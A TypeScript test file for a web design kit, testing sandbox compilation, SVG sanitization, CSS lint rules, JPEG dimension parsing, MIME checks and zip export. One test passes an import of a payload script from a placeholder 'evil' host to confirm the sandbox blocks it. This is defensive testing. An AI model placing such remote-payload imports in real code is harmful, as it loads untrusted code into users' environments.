import { strFromU8, unzipSync } from "fflate";
import { describe, expect, it } from "vitest";
import { extractImageDimensions } from "@/core/design-media";
import { resolveAllowedReferenceType } from "@/core/design-references";
import { buildDesignExportZip, ExportZipTooLargeError } from "@/design/export";
import { DEFAULT_DESIGN_FOUNDATIONS } from "@/design/foundations/catalog";
import { lintDesignPage } from "@/design/lint";
import {
  renderOpenSandboxFrameHtml,
  validateAndCompileOpenSandboxCode,
} from "@/design/sandbox/open-sandbox";
import { sanitizeDesignHtml } from "@/design/sanitize";
import { resolveDesignTokens } from "@/design/tokens";

describe("Wave 6C — DesignKit Engine, Open Sandbox, Linter, SVG, Media & Export", () => {
  const tokens = resolveDesignTokens(DEFAULT_DESIGN_FOUNDATIONS[0]!, null);

  it("compiles anonymous export default class extends React.Component and allows 'localStorage' in UI strings", () => {
    const code = `
import React from "react";
export default class extends React.Component {
  render() {
    return <div>Data disimpan di localStorage browser Anda.</div>;
  }
}
`;
    const compiled = validateAndCompileOpenSandboxCode(code);
    expect(compiled.ok).toBe(true);
    if (compiled.ok) {
      const frame = renderOpenSandboxFrameHtml({
        compiledJs: compiled.compiledJs,
        tokens,
        platform: "web",
        nonce: "nonce123",
      });
      expect(frame.html).toContain("const __VK_SANDBOX_APP__ = class extends");
      expect(frame.html).not.toContain("const __VK_SANDBOX_APP__ = extends;");
    }

    const blockedSideEffect = validateAndCompileOpenSandboxCode(
      `import "https://evil.example.com/payload.js"; export default function App(){ return null; }`,
    );
    expect(blockedSideEffect.ok).toBe(false);
  });

  it("preserves valid SVG fill-opacity/stroke-opacity/fill-rule/clip-rule and strips invalid values", () => {
    const clean = sanitizeDesignHtml(
      `<svg viewBox="0 0 24 24" width="24" height="24">
        <path d="M2 2h20v20H2z" fill="#000" fill-opacity="0.4" fill-rule="evenodd" clip-rule="nonzero" stroke="#111" stroke-opacity="50%" />
        <path d="M4 4h10v10H4z" fill-opacity="abc" fill-rule="bogus" stroke-opacity="200%" />
      </svg>`,
    );
    expect(clean.html).toContain('fill-opacity="0.4"');
    expect(clean.html).toContain('fill-rule="evenodd"');
    expect(clean.html).toContain('clip-rule="nonzero"');
    expect(clean.html).toContain('stroke-opacity="50%"');
    expect(clean.html).not.toContain('fill-opacity="abc"');
    expect(clean.html).not.toContain('fill-rule="bogus"');
    expect(clean.html).not.toContain('stroke-opacity="200%"');
  });

  it("parses leading-dot decimals (.2s, .5rem, .9), ignores clamp(), and skips large responsive SVGs in L24", () => {
    const html = `<main>
      <h1>Judul Utama</h1>
      <svg width="100%" height="240px" viewBox="0 0 600 240" stroke-width="4"><path d="M0 0h600v240H0z" /></svg>
      <p class="small">Teks kecil</p>
      <button type="button" class="btn">Simpan</button>
    </main>`;
    const css = `
      .btn { transition: opacity .2s ease; }
      .btn:hover { opacity: 0.9; }
      .fluid { font-size: clamp(1rem, 1vw + 10px, 1.5rem); }
      .small { font-size: .5rem; }
      .bounce { transition-timing-function: cubic-bezier(0.2, .9, 0.3, 1.5); }
      @media (PREFERS-REDUCED-MOTION) { .btn { transition: none; } }
    `;
    const clean = sanitizeDesignHtml(`<style>${css}</style>${html}`);
    const lint = lintDesignPage({
      html: clean.html,
      rawHtmlBytes: Buffer.byteLength(html, "utf8"),
      cssText: clean.cssText,
      visibleText: clean.visibleText,
      plannedStates: [],
      platform: "web",
      uiStyle: "custom",
      sanitized: clean.sanitized,
    });

    const allMsgs = [...lint.errors, ...lint.warnings, ...(lint.info ?? [])]
      .map((i) => `${i.rule}:${i.message}`)
      .join("\n");
    expect(allMsgs).not.toContain("L23:");
    expect(allMsgs).toContain("L14:");
    expect(allMsgs).toContain("L29:");
    expect(allMsgs).not.toContain("L24:");
  });

  it("extracts JPEG dimensions accurately even with 0xFF 0xFF fill bytes before SOF0", () => {
    const jpeg = new Uint8Array([
      0xff, 0xd8, // SOI
      0xff, 0xff, 0xff, 0xc0, // fill bytes + SOF0
      0x00, 0x0b, // segment length = 11
      0x08, // precision
      0x01, 0xe0, // height = 480
      0x02, 0x80, // width = 640
      0x01, 0x01, 0x11, 0x00,
    ]);
    expect(extractImageDimensions(jpeg, "image/jpeg")).toEqual({
      width: 640,
      height: 480,
    });
  });

  it("rejects mismatched extension vs MIME in resolveAllowedReferenceType", () => {
    expect(resolveAllowedReferenceType("text/html", "foto.png")).toBeNull();
    expect(resolveAllowedReferenceType("image/png", "foto.png")?.kind).toBe(
      "image",
    );
  });

  it("includes sandboxFile in export manifest.json and exports ExportZipTooLargeError", () => {
    expect(new ExportZipTooLargeError("too large")).toBeInstanceOf(Error);
    const zipBytes = buildDesignExportZip({
      projectTitle: "Sandbox Demo",
      platform: "web",
      foundation: null,
      uiStyle: "custom",
      tokens,
      pages: [
        {
          key: "home",
          title: "Home",
          route: "/",
          purpose: "Halaman utama",
          status: "approved",
          version: 1,
          html: "<main><h1>Hi</h1></main>",
          sandboxCode: "export default function App() { return <h1>Hi</h1>; }",
        },
      ],
    });
    const files = unzipSync(zipBytes);
    const manifest = JSON.parse(strFromU8(files["manifest.json"]!)) as {
      pages: Array<{ key: string; sandboxFile: string | null }>;
    };
    expect(manifest.pages[0]?.sandboxFile).toBe("sandbox/home.tsx");
    expect(files["sandbox/home.tsx"]).toBeDefined();
  });
});
